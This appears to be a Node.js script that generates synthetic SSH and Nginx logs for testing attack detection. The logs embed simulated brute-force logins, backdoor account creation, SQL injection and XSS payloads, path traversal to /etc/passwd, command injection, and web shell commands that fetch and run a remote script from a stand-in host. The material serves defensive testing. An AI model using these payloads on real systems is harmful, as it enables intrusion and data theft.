// Gera samples/auth.log e samples/access.log: um dia de tráfego normal com ataques no meio.
// Determinístico (mesma semente, mesmos arquivos). IPs só de faixas de documentação
// (RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) e CGNAT (RFC 6598: 100.64.0.0/10).
//
//   node tools/gerar-amostras.mjs

import { writeFileSync, mkdirSync } from 'node:fs';

let seed = 0x5e17a;
const rand = () => {
  seed |= 0; seed = (seed + 0x6d2b79f5) | 0;
  let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
  t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
  return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
};
const int = (a, b) => a + Math.floor(rand() * (b - a + 1));
const pick = (arr) => arr[Math.floor(rand() * arr.length)];

const OFFSET = '-03:00';
const DAY0 = Date.parse(`2026-12-10T00:00:00${OFFSET}`);
const at = (h, m = 0, s = 0) => DAY0 + ((h * 60 + m) * 60 + s) * 1000;
const pad = (n, w = 2) => String(n).padStart(w, '0');
const local = (ts) => new Date(ts - 3 * 3_600_000); // horário de Brasília, sem horário de verão

// ------------------------------------------------------------------ auth.log (formato RFC 3339, padrão do rsyslog moderno)
const HOST = 'srv-web01';
const auth = [];
const isoTs = (ts) => {
  const d = local(ts);
  return `${d.getUTCFullYear()}-${pad(d.getUTCMonth() + 1)}-${pad(d.getUTCDate())}T${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}.${pad(int(0, 999999), 6)}${OFFSET}`;
};
const pid = () => int(1000, 65000);
const A = (ts, proc, msg) => auth.push([ts, `${isoTs(ts)} ${HOST} ${proc}: ${msg}`]);
const port = () => int(32768, 60999);

// rotina: cron de hora em hora, logins dos admins, sudo do dia a dia
for (let h = 0; h < 24; h++) {
  const p = pid();
  A(at(h, 17), `CRON[${p}]`, 'pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)');
  A(at(h, 17, 1), `CRON[${p}]`, 'pam_unix(cron:session): session closed for user root');
}
const admins = [['kevs', '100.64.12.10'], ['ana', '100.64.12.15']];
for (const [user, ip] of admins) {
  for (const h of [8, 13, 19]) {
    const t = at(h, int(0, 50), int(0, 59));
    const p = pid();
    A(t, `sshd[${p}]`, `Accepted publickey for ${user} from ${ip} port ${port()} ssh2: ED25519 SHA256:${'x'.repeat(8)}`);
    A(t + 1000, `sshd[${p}]`, `pam_unix(sshd:session): session opened for user ${user}(uid=1000) by (uid=0)`);
    A(t + 60_000, `sudo[${pid()}]`, `    ${user} : TTY=pts/0 ; PWD=/home/${user} ; USER=root ; COMMAND=/usr/bin/systemctl status nginx`);
    A(t + 90_000, `sudo[${pid()}]`, `    ${user} : TTY=pts/0 ; PWD=/home/${user} ; USER=root ; COMMAND=/usr/bin/apt update`);
  }
}
// admin que errou a senha duas vezes: NÃO deve virar alerta
{
  const t = at(10, 4, 12);
  A(t, `sshd[${pid()}]`, `Failed password for kevs from 100.64.12.10 port ${port()} ssh2`);
  A(t + 6000, `sshd[${pid()}]`, `Failed password for kevs from 100.64.12.10 port ${port()} ssh2`);
  A(t + 14000, `sshd[${pid()}]`, `Accepted password for kevs from 100.64.12.10 port ${port()} ssh2`);
}
// ruído de internet: tentativas soltas, abaixo dos limites
for (const [ip, h] of [['192.0.2.77', 1], ['192.0.2.91', 9], ['198.51.100.140', 15], ['203.0.113.201', 21]]) {
  for (let i = 0; i < 3; i++) {
    const t = at(h, int(0, 59), int(0, 59));
    const u = pick(['admin', 'test', 'ubuntu']);
    A(t, `sshd[${pid()}]`, `Invalid user ${u} from ${ip} port ${port()}`);
    A(t + 2000, `sshd[${pid()}]`, `Failed password for invalid user ${u} from ${ip} port ${port()} ssh2`);
  }
}
// password spraying: 198.51.100.23 testa várias contas com poucas senhas
{
  let t = at(2, 10);
  const users = ['admin', 'test', 'oracle', 'postgres', 'ubuntu', 'guest', 'user', 'ftp', 'git', 'deploy'];
  for (let round = 0; round < 3; round++) {
    for (const u of users) {
      t += int(4, 9) * 1000;
      const known = ['ubuntu', 'git', 'deploy'].includes(u);
      if (!known) A(t, `sshd[${pid()}]`, `Invalid user ${u} from 198.51.100.23 port ${port()}`);
      A(t + 1500, `sshd[${pid()}]`, `Failed password for ${known ? '' : 'invalid user '}${u} from 198.51.100.23 port ${port()} ssh2`);
    }
    t += 4 * 60_000;
  }
}
// a cadeia principal: 203.0.113.45 força bruta → login → sudo bash → conta nova
{
  let t = at(3, 2);
  for (let i = 0; i < 140; i++) {
    t += int(2, 6) * 1000;
    const u = i < 100 ? 'root' : 'deploy';
    A(t, `sshd[${pid()}]`, `Failed password for ${u} from 203.0.113.45 port ${port()} ssh2`);
  }
  t += 4000;
  const p = pid();
  A(t, `sshd[${p}]`, `Accepted password for deploy from 203.0.113.45 port ${port()} ssh2`);
  A(t + 1000, `sshd[${p}]`, 'pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)');
  A(t + 75_000, `sudo[${pid()}]`, '  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash');
  A(t + 140_000, `sudo[${pid()}]`, '  deploy : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash sysbackup');
  A(t + 141_000, `useradd[${pid()}]`, 'new user: name=sysbackup, UID=1002, GID=1002, home=/home/sysbackup, shell=/bin/bash, from=/dev/pts/1');
  A(t + 170_000, `sudo[${pid()}]`, '  deploy : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/passwd sysbackup');
}

// ------------------------------------------------------------------ access.log (Nginx, formato combined)
const web = [];
const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const clf = (ts) => {
  const d = local(ts);
  return `${pad(d.getUTCDate())}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())} -0300`;
};
const W = (ts, ip, method, path, status, bytes, ua, ref = '-') =>
  web.push([ts, `${ip} - - [${clf(ts)}] "${method} ${path} HTTP/1.1" ${status} ${bytes} "${ref}" "${ua}"`]);

const BROWSERS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0',
];
const PAGES = ['/', '/produtos', '/produtos/12', '/produtos/31', '/produtos/7', '/carrinho', '/sobre', '/contato', '/busca?q=caf%C3%A9', '/busca?q=queijo+minas'];
const ASSETS = ['/static/app.js', '/static/style.css', '/img/logo.svg', '/img/banner.webp', '/favicon.ico'];

// visitantes normais ao longo do dia (com picos no horário comercial)
for (let i = 0; i < 380; i++) {
  const ip = `100.${int(64, 127)}.${int(0, 255)}.${int(1, 254)}`;
  const ua = pick(BROWSERS);
  const h = rand() < 0.75 ? int(8, 22) : int(0, 23);
  let t = at(h, int(0, 59), int(0, 59));
  const pages = int(1, 5);
  for (let p = 0; p < pages; p++) {
    const page = pick(PAGES);
    W(t, ip, 'GET', page, 200, int(3000, 18000), ua, p ? 'https://loja.exemplo.com.br/' : '-');
    for (const a of ASSETS) if (rand() < 0.6) W(t + int(100, 900), ip, 'GET', a, rand() < 0.4 ? 304 : 200, int(200, 90000), ua, 'https://loja.exemplo.com.br' + page);
    if (rand() < 0.04) W(t + 500, ip, 'GET', '/produtos/999', 404, 162, ua);
    t += int(5, 90) * 1000;
  }
  if (rand() < 0.15) W(t, ip, 'POST', '/login', rand() < 0.8 ? 302 : 200, 0, ua, 'https://loja.exemplo.com.br/login');
}

// 01:40 — 203.0.113.45 faz reconhecimento do site (o mesmo IP que vai atacar o SSH às 03:02)
{
  let t = at(1, 40);
  W(t, '203.0.113.45', 'GET', '/', 200, 14211, 'WhatWeb/0.5.5');
  const words = ['admin', 'administrator', 'backup', 'backups', 'old', 'test', 'dev', 'api', 'api/v1', 'console', 'dashboard',
    'login', 'panel', 'cpanel', 'manager', 'uploads', 'files', 'tmp', 'private', 'config', 'includes', 'install', 'setup',
    'wp-admin', 'wp-login.php', 'xmlrpc.php', 'phpinfo.php', 'info.php', 'server-status', 'phpmyadmin', 'pma', 'db', 'sql',
    'cgi-bin', 'scripts', 'logs', 'debug', 'staging', 'beta', 'portal', 'user', 'users', 'account', 'register', 'shop', 'cart'];
  for (let r = 0; r < 4; r++) {
    for (const w of words) {
      t += int(150, 700);
      const st = w === 'login' ? 200 : w === 'admin' ? 301 : 404;
      W(t, '203.0.113.45', 'GET', `/${w}${r ? `/${['index.php', '.bak', 'old', 'v2'][r]}` : ''}`, st, st === 404 ? 162 : 5120, 'gobuster/3.6');
    }
  }
  for (const [path, st, b] of [['/.env', 404, 162], ['/.git/config', 200, 312], ['/.git/HEAD', 200, 23], ['/backup.zip', 404, 162], ['/backup.sql', 404, 162], ['/.aws/credentials', 404, 162]]) {
    t += int(300, 900);
    W(t, '203.0.113.45', 'GET', path, st, b, 'gobuster/3.6');
  }
}

// 03:40 — nikto barulhento de 203.0.113.99
{
  let t = at(3, 40);
  const probes = ['/cgi-bin/test.cgi', '/admin.php', '/phpmyadmin/', '/server-status', '/.htpasswd', '/config.php.bak', '/test.php',
    '/wp-config.php', '/.DS_Store', '/README', '/CHANGELOG.txt', '/crossdomain.xml', '/clientaccesspolicy.xml', '/.svn/entries', '/web.config', '/icons/README'];
  for (let i = 0; i < 130; i++) {
    t += int(80, 400);
    W(t, '203.0.113.99', pick(['GET', 'GET', 'HEAD', 'OPTIONS']), pick(probes) + (rand() < 0.3 ? `?${int(1, 999)}` : ''), rand() < 0.92 ? 404 : 403, 162,
      `Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:${pad(int(1, 9999), 6)})`);
  }
}

// 04:10 — sqlmap em cima do parâmetro id
{
  let t = at(4, 10);
  const payloads = [
    "1", "1'", "1\"", "1 AND 1=1", "1 AND 1=2", "1' AND '1'='1", "1' OR '1'='1", "1) AND (1=1",
    '1 UNION ALL SELECT NULL-- -', '1 UNION ALL SELECT NULL,NULL-- -', '1 UNION ALL SELECT NULL,NULL,NULL-- -',
    "1 UNION ALL SELECT NULL,CONCAT(0x716a,table_name,0x7176),NULL FROM information_schema.tables-- -",
    '1 AND SLEEP(5)', "1' AND SLEEP(5) AND 'a'='a", '1 AND EXTRACTVALUE(1,CONCAT(0x5c,version()))', '1;WAITFOR DELAY \'0:0:5\'--',
  ];
  for (let r = 0; r < 3; r++) {
    for (const p of payloads) {
      t += int(500, 2500);
      W(t, '198.51.100.7', 'GET', `/produtos?id=${encodeURIComponent(p)}`, pick([200, 200, 500]), int(900, 16000), 'sqlmap/1.8.11#stable (https://sqlmap.org)');
    }
  }
}

// 05:02 — XSS na busca
{
  let t = at(5, 2);
  for (const p of ['<script>alert(1)</script>', '"><svg onload=alert(document.domain)>', '<img src=x onerror=alert(1)>', 'javascript:alert(document.cookie)', '\'-alert(1)-\'']) {
    t += int(4, 20) * 1000;
    W(t, '198.51.100.61', 'GET', `/busca?q=${encodeURIComponent(p)}`, 200, int(4000, 6000), BROWSERS[4]);
  }
}

// 05:31 — path traversal que funcionou
{
  let t = at(5, 31);
  for (const [p, st, b] of [['../etc/passwd', 400, 150], ['../../etc/passwd', 400, 150], ['....//....//etc/passwd', 400, 150], ['../../../../etc/passwd', 200, 1840], ['../../../../proc/self/environ', 403, 150]]) {
    t += int(3, 9) * 1000;
    W(t, '198.51.100.88', 'GET', `/download?file=${encodeURIComponent(p)}`, st, b, 'curl/8.5.0');
  }
}

// 06:12 — upload de web shell e execução de comandos
{
  let t = at(6, 12);
  const ua = 'python-requests/2.32.3';
  W(t, '192.0.2.150', 'GET', '/perfil/avatar', 200, 3400, ua);
  W(t += 4000, '192.0.2.150', 'POST', '/perfil/avatar', 200, 220, ua);
  for (const c of ['id', 'whoami', 'uname -a', 'cat /etc/passwd', 'wget http://192.0.2.200/x.sh -O /tmp/x.sh', 'bash /tmp/x.sh']) {
    t += int(5, 25) * 1000;
    W(t, '192.0.2.150', 'GET', `/uploads/avatar.php?cmd=${encodeURIComponent(c)}`, 200, int(40, 2000), ua);
  }
  W(t += 9000, '192.0.2.150', 'GET', `/ping?host=${encodeURIComponent('127.0.0.1;cat /etc/passwd')}`, 200, 1900, ua);
}

// ------------------------------------------------------------------ grava
mkdirSync(new URL('../samples/', import.meta.url), { recursive: true });
for (const [name, rows] of [['auth.log', auth], ['access.log', web]]) {
  rows.sort((a, b) => a[0] - b[0]);
  writeFileSync(new URL(`../samples/${name}`, import.meta.url), rows.map((r) => r[1]).join('\n') + '\n');
  console.log(`samples/${name}: ${rows.length} linhas`);
}
